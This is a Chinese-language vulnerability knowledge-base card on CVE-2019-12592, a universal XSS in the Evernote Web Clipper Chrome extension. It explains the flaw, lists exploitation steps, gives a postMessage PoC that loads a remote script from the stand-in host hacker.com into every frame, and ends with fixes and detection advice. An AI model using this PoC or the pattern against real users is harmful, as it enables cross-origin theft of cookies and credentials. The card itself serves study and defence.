---
id: web-generic-xss-chrome-extension-getbundleurl-resource-path-concat-universal-xss
title: Chrome 扩展 _getBundleUrl 资源路径拼接缺陷致 Universal XSS：postMessage 触发 installAndSerializeAll 向所有 frame 注入任意外部脚本
type: scenario
domain: web
path: web/generic/xss
technique: chrome-extension-bundle-url-resource-path-concat-universal-xss
tags:
- web
- xss
- universal-xss
- chrome-extension
- content-script
- postmessage
- iframe
- cve-2019-12592
cve:
- CVE-2019-12592
affected_versions: Evernote Web Clipper ≤ 7.1.1（原文：修复后版本号需大于 7.1.1）
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1309
  verified_at: '2026-12-15T21:16:07+08:00'
  notes: 已对照原文全文与全部5张图核对：manifest 片段（matches http/https/ftp、all_frames true、BrowserFrameLoader.js）、installAllFrameSerializers 代码、_getBundleUrl 仅 typeof string 即拼接 ${e}${s}、EN_request/EN_installAndSerializeAll postMessage 消息与资源URL https://hacker.com/evil.js?q= 均与截图一致；原文明确 CVE-2019-12592 与修复版本号需大于 7.1.1，初稿 affected_versions ≤ 7.1.1（附原文标记）正确未改动；原文未给完整可运行 exploit 页面，卡片已注明。无 sources 字段（正文 resources 词非来源字段），domain web 等于 path 第一段，路径 web/generic/xss 合法。dedup 仅自身 duplicate，次候选 web-generic-browser-extension-postmessage-forged-message（new，cos 0.8739）为不同 sink 的伪造消息卡、非同链；dup-scan.json 不涉及本篇。
url: /docs/web/generic/xss/web-generic-xss-chrome-extension-getbundleurl-resource-path-concat-universal-xss/
draft: false
kb_aliases:
- Evernote Web Clipper XSS
- 印象笔记剪藏 Universal XSS
- CVE-2019-12592
- 浏览器扩展 Universal XSS
- EN_installAndSerializeAll
- BrowserFrameLoader 注入链
- _getBundleUrl 路径拼接
- resourcePath 任意脚本 URL
---

## 一句话结论

Evernote Web Clipper（印象笔记·剪藏）Chrome 扩展用 BrowserFrameLoader.js 内容脚本（manifest `all_frames: true`、匹配 http/https/ftp 全站）充当消息加载器：网页可通过 `window.postMessage` 发送 `EN_request` / `EN_installAndSerializeAll` 命令触发它调用 `installAllFrameSerializers`；而 `_getBundleUrl(e, s)` 只检查 `typeof e == "string"` 就 `return \`${e}${s}\`` 直接拼接，攻击者把 `resourcePath` 传成远程 URL（如 `https://hacker.com/evil.js?q=`）即可让扩展把任意外部脚本注入页面所有 frame（含跨域第三方服务 iframe），打破同源隔离以用户身份窃取 cookie/凭证/隐私，即 CVE-2019-12592（Universal XSS，影响超 470 万用户）。

## 原理

- **注入链起点 manifest**：`BrowserFrameLoader.js` 以 content script 形式注入所有页面与 frame（`matches: http://*/*, https://*/*, ftp://*/*`，`all_frames: true`）；原文指出它是唯一用 `all_frames` 的脚本以减小攻击面。其作用是作为扩展的“C2 服务器”把其它必需代码加载进页面。
- **通信信道**：脚本用 `window.postMessage`（Windows 消息机制）通信，仅对少量消息类型提供 handler；其中之一是 `installAndSerializeAll` 命令，用于注入第二阶段 `FrameSerializer.js` 并执行序列化。该弱认证方案本身没有问题，但运行在 web 沙箱环境中的页面脚本能够触发该命令，消息 handler 的命令请求参数作为 payload 域。
- **真正漏洞点 `_getBundleUrl`**：调用方 `installAllFrameSerializers({resourcePath: e, target: s})` 返回 `Promise.all([ this._installScript(this._getBundleUrl(e, "FrameSerializer.js")), this._installChildFrameSerializers({ target: s, resourcePath: e }) ])`；实现为
  ```js
  _getBundleUrl(e, s) {
      if ("string" === typeof e) return `${e}${s}`;
      throw new Error("No resources path specified!")
  }
  ```
  只做类型检查，未校验 `e` 必须指向 `chrome-extension://` 扩展自身域，URL 的第一部分（origin）被 handler 的 `resourcePath` 输入操控。传入 `https://hacker.com/evil.js?q=` 时拼出 `https://hacker.com/evil.js?q=FrameSerializer.js`，扩展将其当作自身脚本注入。
- **为何是 Universal XSS**：`installAllFrameSerializers` 会向 target 匹配的所有 frame（经 `_installChildFrameSerializers` 递归）注入该脚本；扩展内容脚本的注入特权可直接进入跨域第三方服务 iframe，绕过同源策略把攻击者控制的脚本送进所有目标 frame——不需要目标站点本身存在漏洞，对每个目标站点定制 payload 即可窃取 cookie、凭证、隐私数据并像用户一样执行动作。
- **完整攻击流程**：受害者访问攻击者恶意站点（经社交媒体、邮件、被黑博客评论等引流）→ 恶意站点加载目标站点中隐藏的合法 iframe → 恶意站点触发漏洞，Evernote 内部基础设施把攻击者控制的 payload 注入 iframe 环境。

## 触发条件

- 受害者安装受影响版本（≤ 7.1.1）的 Evernote Web Clipper Chrome 扩展。
- 用户访问攻击者可控的 http/https 页面（扩展 content script 匹配全站且注入所有 frame）。
- 页面中存在攻击者预先嵌入的目标站点合法 iframe（攻击目标，例如承载敏感信息的第三方服务）。
- 扩展消息格式可被网页脚本构造并通过 `window.postMessage` 到达 BrowserFrameLoader.js 的 handler（弱认证）。

## 利用步骤

1. 确认受害者安装了带有该漏洞的 Evernote Web Clipper 扩展。
2. 攻击者页面中预先加载目标站点的隐藏合法 iframe（第三方服务页面），并准备定制的窃取 payload `https://hacker.com/evil.js?q=`。
3. 页面 JS 执行 `window.postMessage` 发送 `EN_request` 消息，`name` 为 `EN_installAndSerializeAll`，`data.resourcePath` 设为远程 URL 前缀。
4. 扩展 `BrowserFrameLoader.js` 的消息 handler 收到后调用 `installAndSerializeAll` → `installAllFrameSerializers` → `_getBundleUrl(resourcePath, "FrameSerializer.js")` 拼出攻击者 URL（`...evil.js?q=FrameSerializer.js`），随后扩展向页面与所有目标 frame 注入该远程脚本。
5. 攻击者脚本在目标 iframe 的跨域域名环境中执行，绕过同源策略读取 cookie/凭证/隐私数据、以用户身份执行操作，并回传攻击者服务器（Guardio 流程图：exploit vulnerability → inject payload from remote url → report sensitive data back）。

## PoC

```js
// 攻击者页面（已嵌入目标站点隐藏 iframe）中执行
window.postMessage({
  "type": "EN_request",
  "messageID": "clipper-serializer-1",
  "name": "EN_installAndSerializeAll",
  "data": {
    "target": ".targets",
    "resourcePath": "https://hacker.com/evil.js?q="
  }
});
// 扩展拼出的脚本 URL：https://hacker.com/evil.js?q=FrameSerializer.js
// → 被 _installScript 注入到页面所有目标 frame
```

原文只给出该 postMessage 消息、`installAllFrameSerializers` 与 `_getBundleUrl` 代码截图，未附完整可运行 exploit 页面。

## 变体与关联

- 同类缺陷模式：扩展把网页可控的 `resourcePath`/路径参数拼进扩展资源 URL 或直接用作脚本 src / importScripts / fetch 目标，导致扩展 origin 下的任意脚本加载。
- 与网页向扩展内容脚本伪造 postMessage 消息调用特权逻辑（web-generic-browser-extension-postmessage-forged-message）对比：同属“内容脚本信任网页 postMessage”，本卡在消息参数上再接 URL 拼接 → 远程脚本注入所有 frame → Universal XSS 与跨域数据访问。
- 放大面：`all_frames: true` 让内容脚本进入所有跨域 iframe；通用 XSS 家族常借助扩展注入特权越过同源策略。

## 检测与防御

- 扩展侧修复：资源路径用白名单/`chrome.runtime.getURL` 限定为扩展自身 origin，`resourcePath` 只允许相对资源名、禁止外部 URL；postMessage handler 校验 `event.origin` 与 `event.source`，并对消息做 schema 校验；不要用字符串拼接构造脚本 URL。
- 用户侧：升级 Evernote Web Clipper 到 > 7.1.1（原文：确保版本号大于 7.1.1；在 `chrome://extensions/?id=pioclpoplcdbaefihamjohnefbikjilc` 查看）。
- 检测：页面出现含 `EN_request`/`installAndSerializeAll` 等扩展命令字段的 postMessage，或扩展向外部域名请求以 `FrameSerializer.js` 结尾的脚本；扩展权限最小化、慎用 `all_frames`。
